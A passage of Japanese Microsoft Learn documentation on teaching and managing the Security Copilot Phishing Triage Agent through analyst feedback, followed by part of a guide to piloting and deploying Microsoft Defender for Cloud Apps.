4. フィードバックを適用するには、[ **このフィードバックを使用してエージェントに教える**] を選択します。 ガイドを使用して、効果的な入力を作成するのに役立つフィードバックを記述し、[**フィードバックの評価**] を選択すると、エージェントがフィードバックをレッスンに変換する方法をプレビューし、結果が意図と一致するかどうかを評価できます。 さらに、フィードバック評価では、基本的な安全性チェックを実行して、適用されたフィードバックがエージェントが使用するために関連しており、以前のフィードバックと競合していないことを確認します。

    注:

    アラートごとに 1 回だけエージェントにフィードバックを提供でき、特に True Positive (フィッシング) または False Positive (悪意のない) を選択することで、フィッシング アラートを分類する方法をエージェントに教えるためだけに使用できます。 レッスンを保存する前に、常にフィードバックを確認し、AI によって生成された応答を確認してください。
5. 結果が期待に応える場合は、エージェントのメモリにレッスンを挿入して、将来の決定に影響を与えることができます。 [ **保存] を** 選択してレッスンを保存し、該当する場合はエージェントのメモリにレッスンとして保存します。 すべてのフィードバックは監査目的で記録され、エージェントのメモリに追加されたレッスンは 、フィードバック管理ページで後で確認できます。

エージェントは、保存されたフィードバックを利用して、今後同様のアラートをトリアージして分類します。 フィードバックの特性に一致する関連アラートを受信すると、エージェントはこのフィードバックを適用して分類を決定し、意思決定プロセスのサポート証拠として組み込みます。

#### フィードバックを記述するためのベスト プラクティス

レッスンでは、エージェントがアラートが本物のフィッシング脅威か誤報かを判断するのに役立つ体系的なガイドラインが提供されます。 エージェントにフィードバックが効果的に組み込まれるようにするには、フィッシングトリアージ エージェントに入力を提供する際に、次のベスト プラクティスに従います。

1. **フィードバックが関連性があり、コンテキストに合っていることを確認します。** フィードバックは、現在レビュー中のメールにのみ関連する必要があります。 また、割り当てた更新された分類と一致する必要もあります。
2. **説明的で具体的である。** メールの特性を明確に説明します。 エージェントがコンテキストを理解するのに役立つ、電子メールの件名、メッセージ本文、送信者、受信者などの関連する詳細を指定します。 複数の詳細を含む特定のフィードバックにより、有効性が向上します。
3. **明確さと決定的性を確保します。** 漠然とした記述や普遍的な記述は避けてください。 明確で実用的なフィードバックを提供します。 決定的で明確な識別用語を使用します。
4. **以前のフィードバックと一致する。** エージェントを混乱させたり、決定の正確性を低下させたりする可能性のある矛盾を回避するために、新しいフィードバックが以前に提供されたものと一致していることを確認します。 以前に送信されたすべての入力は 、エージェントのフィードバック管理 ページで確認できます。
5. **エージェントによるフィードバックの解釈を確認します。** フィードバックを送信するときは、常にフィードバックが正確にレッスンに翻訳されていることを確認します。 レッスンに意図が反映され、元の入力との整合性が維持されていることを確認します。 AI によって生成された応答の有効性を確認して、シナリオに適用できることを確認します。

エージェントにフィードバックを書き込む方法の例を次に示します。

| 領域 | 適切に記述されたフィードバックの例 | 失敗につながる可能性があるフィードバックの例 | 比較 |
| --- | --- | --- | --- |
| 送信者に関するフィードバック | 特典プロバイダーからのメールは、"@benefits.company.com" から送信する必要があります。 | インシデントの 2 番目のアラートの送信者は正当ではありません。 | フィードバックは、現在のアラートとそのコンテキストの電子メールに関連している必要があります。 選択した分類 (フィードバックに明示的に記載されていない場合でも) に関連付けられ、同様の将来のアラートに使用されます。 |
| 送信者と電子メールの本文に関するフィードバック | ファイル共有またはドキュメント アクセスを提供する電子メールは、承認されたプロバイダー Contoso.com からのみ送信する必要があります。 | ファイル共有またはドキュメント アクセスを提供するメールは、承認されたプロバイダーからのみ送信する必要があります。 | 適切に記述されたフィードバックでは、特定の要件 (送信者ドメインなど) が明確に示されていますが、あいまいな参照 ("承認されたプロバイダー" など) には実用的な情報は含まれません。 |
| メールの件名に関するフィードバック | 件名に課金トランザクションの要求が含まれている電子メールは、organizationでは許可されず、フィッシングと見なされます。 | 対象に肯定的な自然感情がある場合は、正当です。 | 説明的で具体的なフィードバックは効果的に検証できますが、主観的なフィードバックは意図しない結果につながる可能性があります。 |
| 電子メール本文に関するフィードバック | 資格情報の検証を要求する電子メールには、特定のアカウントまたはサービスへの参照が含まれている必要があります。 詳細を含まない汎用の "アカウントの確認" 要求は、フィッシングとして扱う必要があります。 | このメールはフィッシングとして扱う必要があります。 | 詳細情報を含むフィードバックは明確に理解される可能性が高くなりますが、詳細が不足しているフィードバックはさまざまな方法で解釈され、予測できない結果につながる可能性があります。 |
| 受信者とメール本文に関するフィードバック | このメールは複数の従業員に送信され、本文は受信者に、その内容を説明せずに "重要な添付ファイル" をダウンロードするように指示します。正当な電子メールでは常に添付ファイルの詳細が指定されます。 | 添付ファイルを含む大量の内部メールはフィッシングです。 | 正当なメールでよく見られる特定の不足している詳細を強調するフィードバックの方が効果的です。 広範な一般化 (大量の電子メール) やあいまいな用語 ("内部" など) を含むフィードバックは、真の肯定的な数が多すぎる可能性があります。 |
| 受信者とドメインに関するフィードバック | 新しい請負業者のオンボードメールは、正しい受信者に送信されるように、'v-' で始まるメール アドレスにのみ送信する必要があります。 | 請負業者のメールは通常とは異なって見えるので、フィッシングである可能性があります。 | 適切に記述されたフィードバックは、予想される受信者の形式を明確に定義しますが、優柔不断 ("可能性があります") で明確な識別基準が欠けている ("通常とは異なる" ように見える) フィードバックは、検出の信頼性を低下させます。 |

#### フィードバックエラーを解決する

エージェントがフィードバックを受け取ると、それをレッスンに変換します。 エージェントがフィードバックの解釈に成功しない場合は、エラーの原因を示す関連メッセージが表示されます。 エージェントから返されたメッセージに基づいて、これらのエラーに対処できます。

エージェントにフィードバックを書き込むときに発生する可能性があるエラーの例と、それらを解決する方法を次に示します。

| エラー メッセージ | 推奨される操作 |
| --- | --- |
| [Image: 提供されたフィードバックの中に含まれる無関係な情報に関するエラーメッセージをスクリーンショット]してください提供されたフィードバックの一部は、現在エージェントがこの種の入力をサポートしておらず、そのためレッスンに翻訳できないため対応できません。 | フィードバックを書き直し、ベスト プラクティスに従っていることを確認します。 [ **フィードバックの評価]** を選択して再試行します。 |
| [Image: フィードバックの中のサポートされていない機能に関するエラーメッセージをスクリーンショットしてください] フィードバックにはエージェントがサポートできる意見が含まれていますが、手元のメールには関連性がなく、メモリに保存できる実践的な教訓に変換できません。 | フィードバックを書き直し、サポートできるメールの説明に対応していることを確認します。 次に、[ **フィードバックの評価** ] を選択してやり直します。 |
| [Image: 提供されたフィードバック内のデータが矛盾しているというエラーメッセージをスクリーンショット]してください与えられたフィードバックは、同様のメールに対して以前に送られたフィードバックと競合しています。 | フィードバック管理ページで、フィードバック ID を検索して、競合しているフィードバックを表示します。 レビューに基づいて、次のことができます。- フィードバック管理ページで以前のフィードバックを拒否します。 その後、[ **評価** ] を選択してフィードバックをもう一度挿入します。- 競合しない方法で指定したフィードバックを書き直し、[ **フィードバックの評価** ] を選択してエージェントに新しい入力を再評価します。 |

注:

フィードバックエラーを解決しないことを選択できます。 フィードバックを残し、エージェントを教えるためのボックスをオンにせずに **[保存]** を選択できます。 フィードバックはエージェントのメモリに保存されないため、今後の追跡分類の変更に関するフィードバック管理ページにのみ記載されます。

該当するフィードバックが承認され、保存されると、エージェントは今後同様のアラートをトリアージするときにそれを適用できます。

### フィッシングトリアージエージェントの監視と管理

エージェントメトリックを表示し、エージェントを管理するには、インシデント キューまたは [エージェント] ページの [フィッシングトリアージ エージェント] カードに移動します。

- **[フィッシングトリアージ エージェント**] ページを直接開くには、[**Security Copilot &gt;エージェント**] を選択し、[**使用中のエージェント] で** [フィッシングトリアージ エージェント] を探し、[**エージェントに移動**] を選択します。

    このページは、[ **概要]** と [パフォーマンス] の 2 つのタブ **で**構成されます。

    - [ **概要** ] タブには、エージェントの現在の状態、ID、ロール、および最近のアクティビティの詳細が表示されます。

        [Image: フィッシングトリアージエージェントページの「概要」タブのスクリーンショット。]

        [ **最近のアクティビティ** ] の一覧からアクティビティを選択して、エージェントの調査とエージェントの完全なワークフローに関する詳細を表示します。

        [Image: フィッシングトリアージエージェントページから開くアクティビティ詳細ペインのスクリーンショット。]

        [ **完全なエージェント ワークフローを表示** する] を選択して、その特定のアクティビティに対するエージェントの意思決定プロセスをグラフィカルに表示します。

        [Image: フィッシングトリアージエージェントページから開くエージェントのフルワークフローページのスクリーンショット。]
    - [ **パフォーマンス** ] タブには、エージェントのアクティビティに関する主要なメトリック (毎日のアクティビティ、平均トリアージ時間 (MTTT)、SCU の消費量など) が表示されます。

        [Image: フィッシングトリアージエージェントページのパフォーマンスタブのスクリーンショット。]

    ページ右上の省略記号(...)を選択すると、エージェントの アイデンティティや役割の変更、 フィードバックの閲覧・管理、 エージェントの削除など、エージェントの管理オプションにアクセスできます。

    [ **一時停止]** または [ **実行] を** 選択して、エージェントのアクティビティを一時的に停止または再起動します。
- インシデント キューでフィッシング トリアージ エージェント カードを開くには、**調査と対応 &gt; インシデントとアラート &gt; インシデント** を選択します。

    インシデント キューの上にあるフィッシング トリアージ エージェント カードには、次のようなエージェントの主要なメトリックがいくつか表示されます。

    - **対処したインシデント:** エージェントが本当のフィッシング脅威または誤報と分類したユーザー報告のフィッシングアラートを含むインシデント。
    - **解決済みのインシデント:** 誤報のように、もはや追加の対応を必要としないインシデント。

    このデータは、エージェントの影響を示すのに役立ち、より広範な戦略的な会話を通知したり、投資収益率を強調したり、organization全体の自動化のスケーリングに関する意思決定をサポートするために使用できます。

    メトリックは、エージェントのアクティビティに基づいて計算されます。最初に記録されたインシデントから、または過去 30 日間のいずれか新しい方から開始されます。

    [Image: フィッシングトリアージエージェントカードがハイライトされたインシデントキューのスクリーンショット。]

    カードで [**エージェントの管理**] を選択して、[**フィッシングトリアージ エージェント**] ページを開きます。このページには、パフォーマンス メトリックと管理オプションが追加されています。

#### エージェントの ID とロールを変更する

エージェントの ID とロールを管理するには:

1. **Security Copilot &gt; エージェント**を選択し、**使用中のエージェント**の下でフィッシング トリアージ エージェントを探して、**エージェントに移動**を選択します。
2. ページの右上の**省略記号 (...) &gt; エージェントの編集**を選択します。 **[エージェントの編集]** ページが開きます。
3. [ **ID とロール] を選択 &gt; 新しい ID を選択します**。
4. 「エージェントの ID とアクセス許可を割り当てる」の説明に従って、新しい ID を選択します。

#### エージェントへのフィードバックの表示と管理

フィッシングトリアージエージェントは、ユーザーが送信したフィードバックから学習し、時間の経過と伴うパフォーマンスを向上させます。 該当するフィードバックをレッスンとしてメモリに格納します。 フィッシングトリアージエージェントのフィードバックは、 **エージェントのフィードバック** ページで表示および管理できます。

このページでは、エージェントに送信されたすべてのフィードバックの包括的な一覧を提供します。 フィードバックの各部分について、次のような重要な詳細を確認できます。

- エージェントの元の分類とユーザーが適用した変更
- 分類を変更するときに、ユーザーから提供された元のフィードバック
- エージェントによって生成された翻訳されたレッスン (該当する場合)
- フィードバックの状態: 使用中、使用中ではない、または競合している
- フィードバックを提供したユーザー
- フィードバック送信日、フィードバック ID、アラート ID、インシデント ID

[Image: フィードバック管理ページのスクリーンショット]

次の表では、フィードバックの状態について説明します。

| 状態 | 説明 |
| --- | --- |
| 使用中 | フィードバックはエージェントのメモリ内のレッスンに正常に変換され、同様のインシデントのトリアージと分類に積極的に使用されます。 |
| 競合 | 提供されたフィードバックは、同様のインシデントで以前に提供されたフィードバックと競合しています。 フィードバックエラーを解決する方法について説明します。 |
| 使用されていません | フィードバックは、エージェントのメモリに組み込まれていないか、ユーザーが教えるためのマークを付けなかったかのどちらかです。 却下されたレッスンは「未使用」と表示され、監査のためにのみ保持され、インシデントのトリアージや分類には使用されません。 詳細については、詳細パネルを選択してください。 |

ヒント

フィードバックは個別にのみ管理できます。 現在、複数のフィードバック エントリの一括管理はサポートされていません。

ユーザーが送信したフィードバックを表示および管理するには:

1. **Security Copilot &gt; エージェント**を選択し、**使用中のエージェント**の下でフィッシング トリアージ エージェントを探して、**エージェントに移動**を選択します。
2. ページの右上の**省略記号 (...) &gt; エージェントの編集**を選択します。 **[エージェントの編集]** ページが開きます。
3. 左側のウィンドウで [ **フィードバック** ] を選択して、[ **エージェント のフィードバック** ] ページを開きます。
4. フィードバックの一覧からエントリを選択して、[ **フィードバックの確認** ] ウィンドウを開きます。
5. 提供されたフィードバックの詳細、エージェントのレッスン、分類の変更、その他の重要な詳細を確認します。

    [Image: フィードバックの確認ペインのスクリーンショット]
6. 特定のフィードバックを拒否するには、[ **フィードバックの拒否**] を選択します。 エージェントは、今後のトリアージの決定でフィードバックの使用を停止します。

    注:

    提供されたフィードバックを拒否するには、Microsoft Entra IDの**セキュリティ管理者**ロールが必要です。

#### エージェントを削除する

Warnung

エージェントを削除すると、保存されたフィードバックはすべて削除され、新たなインシデントのトリアージや分類が停止します。 過去にトリアージされた事案の履歴は、参考のために保持します。

エージェントを削除するには:

1. **Security Copilot &gt; エージェント**を選択し、**使用中のエージェント**の下でフィッシング トリアージ エージェントを探して、**エージェントに移動**を選択します。
2. ページの右上隅にある省略記号 (...) を選択し、[削除] を選択 **します**。

### よく寄せられる質問

フィッシング トリアージ エージェントに関してよく寄せられる質問に対する回答を次に示します。 エージェントの機能と要件については、「エージェントのしくみと前提条件」を参照してください。

#### エージェントはいつトリガーされますか?

ユーザーがフィッシング詐欺の可能性を報告し、アラートが作成されると、エージェントが自動的に実行されます。

#### フィッシングトリアージ エージェントが重要なのはなぜですか?

フィッシングは、攻撃者がシステムへの初期アクセスを取得する最も一般的な方法の 1 つです。 セキュリティ ツールはほとんどの脅威を効果的にブロックしますが、それでも一部はすり抜けて受信トレイにあふれ込み、疑わしいメールが本物のフィッシング詐欺なのか、無害なスパムなのか、メール ユーザーには見分けがつかないことがあります。 この不確かさは、多くの場合、ユーザーが提出したレポートの流入につながります。 そのため、これらのインシデントを管理することは、Security Operations Center (SOC) アナリストにとって面倒で反復的なタスクになります。 各アラートには最大 30 分の手動トリアージが必要な場合があり、ノイズの中で本物の脅威を探して大量のインシデントをふるいにかけるために多大な労力が必要です。 この取り組みは、重要な要求の完了に専念する限られた時間を持つアナリストを圧倒します。 フィッシングトリアージエージェントは、リアクティブな作業の負担を軽減することで、アナリストがプロアクティブなセキュリティ対策に集中し、最終的に組織の全体的なセキュリティ態勢を強化できるようにします。

#### フィッシングトリアージエージェントは信頼できますか?

Microsoft AIエージェントは、厳格な責任ある AI ガイドラインに従い、すべての AI 標準とセーフガードへの準拠を確保するために徹底的なレビューを実施します。 Security Copilotのフィッシング トリアージ エージェントは、これらのコントロールに完全に組み込まれています。 セットアップ中に、エージェントに ID を割り当て、その操作に必要な最小限のアクセス許可で構成し、不要なアクセス許可がないことを確認します。 すべてのエージェント アクティビティが詳細に記録され、アナリストと管理者がいつでも確認できる完全なフローが記録されます。 organizationの環境に適応するためにエージェントに提供されたフィードバックは、ログに記録され、システムに反映され、必要に応じて管理者によるレビューと変更にアクセスできます。

#### このエージェントは、標準的なセキュリティオーケストレーション、自動化、応答(SOAR)ソリューションとどのように異なるのでしょうか?

SOAR ソリューションと Phishing Triage Agent はどちらもセキュリティ運用の一部の自動化を目的としていますが、そのアプローチは根本的に異なります。 SOAR ツールは、定義済みのロジックと手動チューニングを必要とする静的、ポリシー、およびルールベースのワークフローに依存します。 対照的に、エージェントは再帰的推論を使用して、時間の経過と共に学習、適応、改善するタスクを自律的に完了します。

エージェントは、新しい状況ごとに再プログラミングする必要はありません。 定義された境界内では、目の前のタスクに合わせて調整されるため、従来の自動化よりもはるかに柔軟になります。 堅く反応的ではなく、アナリストのフィードバックに導かれ、実際のデータに基づく環境と脅威の状況と共に継続的に進化します。 セキュリティ チーム向けに構築されたフィッシングトリアージ エージェントは、対応を加速し、手動ワークロードを削減し、アナリストを解放して戦略的イニシアチブに集中できるようにします。

#### エージェントに対する可視性と制御のレベルは何ですか?

Microsoft は、組織がフィッシング トリアージ エージェントの可視性を維持し、継続的な操作を通じて展開から制御するためのツールを提供します。 このエージェントは、公平性、信頼性、安全性、プライバシー、セキュリティ、包括性、透明性、および説明責任に関するマイクロソフトの[責任ある AI (RAI) 基準](https://learn.microsoft.com/ja-jp/copilot/security/rai-faqs-security-copilot-agents)を遵守しています。

管理者は、最小特権の原則に従って、インストール中にエージェントの ID とアクセス レベルを構成します。 セキュリティチームと IT チームは、特定のアクションを承認し、パフォーマンスを監視し、Microsoft Defenderで出力を直接確認できます。 容量の消費量とデータ アクセス制限は、管理者によって構成することもできます。

フィッシングトリアージエージェントは、ゼロトラスト環境内で動作します。 システムは、各操作の意図とスコープを評価することで、すべてのエージェント アクションに組織ポリシーを適用します。 エージェントによって行われたすべての決定、推論、およびアクションは、Defender 内のデシジョン ツリーとして透過的に文書化され、追跡とコンプライアンスのために Microsoft Purview 監査ログに記録されます。

#### フィッシングトリアージエージェントを試してみたい - Microsoft Defenderで設定するにはどうすればよいですか?

エージェントを設定するには、**Microsoft DefenderでSecurity Copilot**にアクセスし、必要な前提条件を満たしている必要があります。 Security Copilotにオンボードしていない場合は、「[Security Copilotの概要](https://learn.microsoft.com/ja-jp/security-copilot/get-started-security-copilot)」を参照するか、Microsoft の担当者にお問い合わせください。 Security Copilotにオンボードした後、エージェントのセットアップ オプションがMicrosoft Defender ポータルで使用できるようになるまで少し時間がかかる場合があります。

#### フィッシング トリアージ エージェントを使ってみましたが、自分の組織でこのエージェントに必要な SCU 容量を見積もるにはどうすればよいですか?

セットアップ後、エージェントは試用期間が終了すると、ワークスペース用にプロビジョニングされた SKU の使用を自動的に開始します。

エージェントが正常に動作するために、組織に十分な SCU があることを確認することが重要です。 今後 SCU の使用状況を評価し、容量を計画するには、[Security Copilot ポータルの使用状況監視ダッシュボードを](https://securitycopilot.microsoft.com/usage-monitoring)参照し、Microsoft Security Copilot[包含モデル](https://learn.microsoft.com/ja-jp/copilot/security/security-copilot-inclusion)の一部として SKU を受け取る権利があるかどうかをチェックします。 ダッシュボードには、次の情報が表示されます。

- **処理済みメールあたりのコスト**
- **時間経過による容量消費**

ダッシュボード データを Excel にエクスポートして、より詳細な分析を行い、エージェント操作のみをフィルター処理することもできます。

SCU の使用状況のニーズを評価したら、organizationの SCU 容量を更新します。 SKU の管理の詳細については、「[Security Copilotでセキュリティ コンピューティング ユニットの使用状況を管理](https://learn.microsoft.com/ja-jp/copilot/security/manage-usage)する」を参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/pilot-deploy-defender-cloud-apps"} -->
## Microsoft Defender for Cloud Apps を試験導入してデプロイするには、どうすればよいですか? - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-cloud-apps
- Summary: organizationのセキュリティ体制を強化するために、Microsoft Defender XDRの一部としてMicrosoft Defender for Cloud Appsをパイロットしてデプロイする方法について説明します。

この記事では、organizationにMicrosoft Defender for Cloud Appsをパイロットしてデプロイするためのワークフローについて説明します。 これらの推奨を活用して、Microsoft Defender for Cloud AppsをMicrosoft Defenderとのエンドツーエンドソリューションの一環としてオンボードしてください。

この記事では、運用環境の Microsoft 365 テナントがあり、この環境でMicrosoft Defender for Cloud Appsのパイロットとデプロイを行っていることを前提としています。 この方法により、パイロット導入中に設定した各種設定やカスタマイズは、[本番展開](https://learn.microsoft.com/ja-jp/defender-cloud-apps/get-started)でも維持されます。

Defender for Office 365は、侵害によるビジネス上の損害を防止または軽減することで、ゼロ トラスト アーキテクチャに貢献します。 詳細については、Microsoft ゼロ トラスト導入フレームワークの[侵害によるビジネス上の損害の防止または軽減](https://learn.microsoft.com/ja-jp/security/zero-trust/adopt/prevent-reduce-business-damage-breach)に関する記事を参照してください。

### Microsoft Defenderのエンドツーエンド展開

この記事は、インシデントの調査と対応を含む Microsoft Defender XDR のコンポーネントの導入に役立つシリーズ全6記事中の第5記事です。

[Image: Microsoft Defender XDR のパイロット導入および展開プロセスにおける Microsoft Defender for Cloud Apps を示す図。]

このシリーズの記事は、エンドツーエンドデプロイの次のフェーズに対応しています。

| 段階 | リンク |
| --- | --- |
| A. パイロットを開始する | [試験運用を開始](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-overview#start-the-pilot) |
| B. Microsoft Defender コンポーネントを試験導入して展開する | - [Defender for Identity をパイロットして展開する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-identity) - [Defender for Office 365をパイロットしてデプロイする](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-office-365) - [Defender for Endpoint の試験導入と展開](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-endpoint) - **Microsoft Defender for Cloud Appsをパイロットしてデプロイする** (この記事) |
| C. 脅威の調査と対応 | [インシデントの調査と対応を実践する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-investigate-respond) |

### Defender for Cloud Appsのワークフローをパイロットしてデプロイする

次の図は、IT 環境に製品またはサービスをデプロイするための一般的なプロセスを示しています。

[Image: パイロット、評価、および完全なデプロイ導入フェーズの図。]

まず、製品またはサービスを評価し、organization内でどのように機能するかを評価します。 次に、テスト、学習、カスタマイズのために、運用環境インフラストラクチャの適切な小さなサブセットを使用して、製品またはサービスをパイロットします。 その後、インフラストラクチャ全体または組織全体を対象とするまで、デプロイの対象範囲を段階的に拡大します。

運用環境でのDefender for Cloud Appsのパイロットとデプロイのワークフローを次に示します。

[Image: Microsoft Defender for Cloud Appsのパイロットとデプロイ ワークフローを示す図。]

次の手順を実行します。

1. Defender for Cloud Appsに接続する
2. Microsoft Defender for Endpointとの統合
3. ファイアウォールやその他のプロキシにログ コレクターをデプロイする
4. パイロット グループを作成する
5. クラウド アプリの検出と管理
6. 条件付きアクセス アプリ制御を構成する
7. クラウド アプリにセッション ポリシーを適用する
8. その他の機能を試す

デプロイ ステージごとに推奨される手順を次に示します。

| デプロイ段階 | 説明 |
| --- | --- |
| 評価する | Defender for Cloud Appsの製品評価を実行します。 |
| パイロット | 運用環境のクラウド アプリの適切なサブセットに対して手順 1 から 4、5 から 8 を実行します。 |
| 全面展開 | 残りのクラウド アプリに対して手順 5 から 8 を実行し、パイロット ユーザー グループのスコープを調整するか、ユーザー グループを追加してパイロットを超えて拡張し、すべてのユーザー アカウントを含めます。 |

#### ハッカーから組織を保護する

Defender for Cloud Appsは、独自の強力な保護を提供します。 しかし、Microsoft Defenderの他の機能と組み合わせることで、Defender for Cloud Appsは共有信号にデータを提供し、攻撃の防止に役立ちます。

サイバー攻撃の例と、Microsoft Defender XDRのコンポーネントが検出と軽減にどのように役立つかを次に示します。

[Image: Microsoft Defender XDR が脅威チェーンをどのように阻止するかを示す図。]

Defender for Cloud Appsは、旅行不可能、資格情報アクセス、異常なダウンロード、ファイル共有、メール転送アクティビティなどの異常な動作を検出し、これらの動作をDefender for Cloud Appsに表示します。 Defender for Cloud Appsは、ハッカーによる横移動や機密データの流出を防ぐのにも役立ちます。

Microsoft Defenderは、すべてのMicrosoft Defenderコンポーネントからの信号を相関させ、攻撃の全ストーリーを提供します。

#### Defender for Cloud Apps の CASB としての役割など

クラウド アクセス セキュリティ ブローカー (CASB) は、エンタープライズ ユーザーと使用するクラウド リソースの間で、ユーザーが配置されている場所や使用しているデバイスに関係なく、リアルタイムでアクセスを仲介するゲートキーパーとして機能します。 サービスとしてのソフトウェア (SaaS) アプリは、ハイブリッド作業環境全体でユビキタスであり、SaaS アプリとそれらが格納する重要なデータを保護することは、組織にとって大きな課題です。

アプリの使用の増加と、会社の境界外の会社のリソースにアクセスする従業員との組み合わせにより、新しい攻撃ベクトルも導入されました。 これらの攻撃に効果的に対処するには、セキュリティ チームには、クラウド アクセス セキュリティ ブローカー (CASB) の従来のスコープを超えて、クラウド アプリ内のデータを保護するアプローチが必要です。

Microsoft Defender for Cloud Appsは、SaaS アプリケーションに対して完全な保護を提供し、次の機能領域でクラウド アプリ データを監視および保護するのに役立ちます。

- シャドウ IT 検出、クラウド アプリの使用状況の可視化、クラウド内のどこからでもアプリベースの脅威に対する保護、情報保護とコンプライアンス評価など、**クラウド アクセス セキュリティ ブローカー (CASB) の基本的な機能**。
- **SaaS セキュリティ体制管理 (SSPM) 機能**により、セキュリティ チームはorganizationのセキュリティ体制を改善できます
- Microsoft の拡張検出と応答 (XDR) ソリューションの一環として、高度な攻撃の完全なキル チェーン全体でシグナルと可視性の強力な相関関係を実現する**高度な脅威保護**
- **アプリ間の保護**。重要なデータとリソースに対するアクセス許可と特権を持つ OAuth 対応アプリにコア脅威シナリオを拡張します。

### クラウド アプリの検出方法

Defender for Cloud Appsがないと、organizationによって使用されるクラウド アプリは管理されず、保護されていません。 環境内で使用されているクラウド アプリを検出するには、次の方法の 1 つまたは両方を実装できます。

- Microsoft Defender for Endpointと統合することで、Cloud Discovery を使用してすばやく起動して実行できます。 このネイティブ統合を使用すると、ネットワーク上およびネットワーク外のWindows 10デバイスとWindows 11デバイス間のクラウド トラフィックに関するデータの収集をすぐに開始できます。
- ネットワークに接続されているすべてのデバイスによってアクセスされたすべてのクラウド アプリを検出するには、ファイアウォールやその他のプロキシにDefender for Cloud Apps ログ コレクターをデプロイします。 このデプロイは、エンドポイントからデータを収集し、分析のためにDefender for Cloud Appsに送信するのに役立ちます。 Defender for Cloud Appsは、さらに多くの機能を提供するために、一部のサードパーティ プロキシとネイティブに統合されます。

この記事には、両方のメソッドのガイダンスが含まれています。

### 手順 1. Defender for Cloud Appsに接続する

ライセンスを確認し、Defender for Cloud Appsに接続するには、「[クイック スタート: Microsoft Defender for Cloud Appsの概要](https://learn.microsoft.com/ja-jp/cloud-app-security/getting-started-with-cloud-app-security)」を参照してください。

ポータルにすぐに接続できない場合は、ファイアウォールの許可リストに IP アドレスを追加する必要がある場合があります。 詳細については、「[Defender for Cloud Appsの基本的なセットアップ](https://learn.microsoft.com/ja-jp/defender-cloud-apps/general-setup)」を参照してください。

それでも問題が解決しない場合は、「 [ネットワーク要件](https://learn.microsoft.com/ja-jp/defender-cloud-apps/network-requirements)」を確認してください。

### 手順 2: Microsoft Defender for Endpointと統合する

Microsoft Defender for Cloud AppsはネイティブにMicrosoft Defender for Endpointと統合されます。 この統合により、Cloud Discovery のロールアウトが簡素化され、企業ネットワークを超えて Cloud Discovery 機能が拡張され、デバイスベースの調査が可能になります。 この統合により、IT 管理のWindows 10およびWindows 11 デバイスからアクセスされているクラウド アプリとサービスが明らかになります。

すでにMicrosoft Defender for Endpointを設定している場合、Microsoft DefenderでDefender for Cloud Appsとの統合設定は切り替え可能です。 統合が有効になった後、Defender for Cloud Appsに戻り、Cloud Discovery ダッシュボードで豊富なデータを表示できます。

これらのタスクを実行するには、「[Microsoft Defender for EndpointとMicrosoft Defender for Cloud Appsの統合](https://learn.microsoft.com/ja-jp/defender-cloud-apps/mde-integration)」を参照してください。

### 手順 3: ファイアウォールやその他のプロキシにDefender for Cloud Apps ログ コレクターをデプロイする

- **ネットワークに接続されているすべてのデバイスのカバレッジについては**、ファイアウォールやその他のプロキシにDefender for Cloud Apps ログ コレクターをデプロイして、エンドポイントからデータを収集し、分析のためにDefender for Cloud Appsに送信します。 詳細については、「 [継続的レポートの自動ログ アップロードを構成する](https://learn.microsoft.com/ja-jp/defender-cloud-apps/discovery-docker)」を参照してください。
- **Defender for Cloud Appsは、一般的なクラウド アプリ用の組み込みのアプリ コネクタを提供します**。 これらのコネクタでは、アプリ プロバイダーの API を使用して、organizationでのこれらのアプリの使用方法をより詳細に把握し、制御できるようにします。 詳細については、「[アプリを接続して、Microsoft Defender for Cloud Appsで可視性と制御を取得](https://learn.microsoft.com/ja-jp/defender-cloud-apps/enable-instant-visibility-protection-and-governance-actions-for-your-apps)する」を参照してください。
- **次のいずれかの Secure Web Gateway (SWG) を使用している場合**、Defender for Cloud Appsはシームレスなデプロイと統合を提供します。

    - [Zscaler](https://learn.microsoft.com/ja-jp/defender-cloud-apps/zscaler-integration)
    - [iboss](https://learn.microsoft.com/ja-jp/defender-cloud-apps/iboss-integration)
    - [Corrata](https://learn.microsoft.com/ja-jp/defender-cloud-apps/corrata-integration)
    - [Menlo セキュリティ](https://learn.microsoft.com/ja-jp/defender-cloud-apps/menlo-integration)
    - [オープン システム](https://learn.microsoft.com/ja-jp/defender-cloud-apps/open-systems-integration)

詳細については、「 [クラウド アプリの検出の概要](https://learn.microsoft.com/ja-jp/defender-cloud-apps/set-up-cloud-discovery)」を参照してください。

### 手順 4. パイロット グループの作成 - パイロット展開のスコープを特定のユーザー グループに設定する

Microsoft Defender for Cloud Appsを使用すると、デプロイのスコープを設定できます。 スコープを使用すると、アプリの監視または監視から除外する特定のユーザー グループを選択できます。 ユーザー グループを含めたり除外したりできます。

詳細については、「 [デプロイを特定のユーザーまたはユーザー グループにスコープを設定する](https://learn.microsoft.com/ja-jp/defender-cloud-apps/scoped-deployment)」を参照してください。

### 手順 5. クラウド アプリの検出と管理

Defender for Cloud Appsで最大限の保護を提供するには、organization内のすべてのクラウド アプリを検出し、その使用方法を管理する必要があります。

#### クラウド アプリを検出する

クラウド アプリの使用を管理するための最初の手順は、organizationで使用されているクラウド アプリを検出することです。 次の図は、クラウド検出がDefender for Cloud Appsでどのように機能するかを示しています。

[Image: クラウド検出を使用したMicrosoft Defender for Cloud Appsのアーキテクチャを示す図。]

この図では、ネットワーク トラフィックを監視し、organizationで使用されているクラウド アプリを検出するために使用できる 2 つの方法があります。

1. Cloud App Discovery は、Microsoft Defender for Endpointとネイティブに統合されます。 Defender for Endpoint は、IT 管理のWindows 10およびWindows 11 デバイスからアクセスされているクラウド アプリとサービスを報告します。
2. ネットワークに接続されているすべてのデバイスでカバレッジを行うには、ファイアウォールやその他のプロキシにDefender for Cloud Apps ログ コレクターをインストールして、エンドポイントからデータを収集します。 コレクターは、分析のためにこのデータをDefender for Cloud Appsに送信します。

#### Cloud Discovery ダッシュボードを表示して、organizationで使用されているアプリを確認する

**クラウド検出ダッシュボード**は、organizationでクラウド アプリがどのように使用されているかについてのより多くの洞察を提供するように設計されています。 使用されているアプリの種類、開いているアラート、organization内のアプリのリスク レベルの概要をひとめで確認できます。

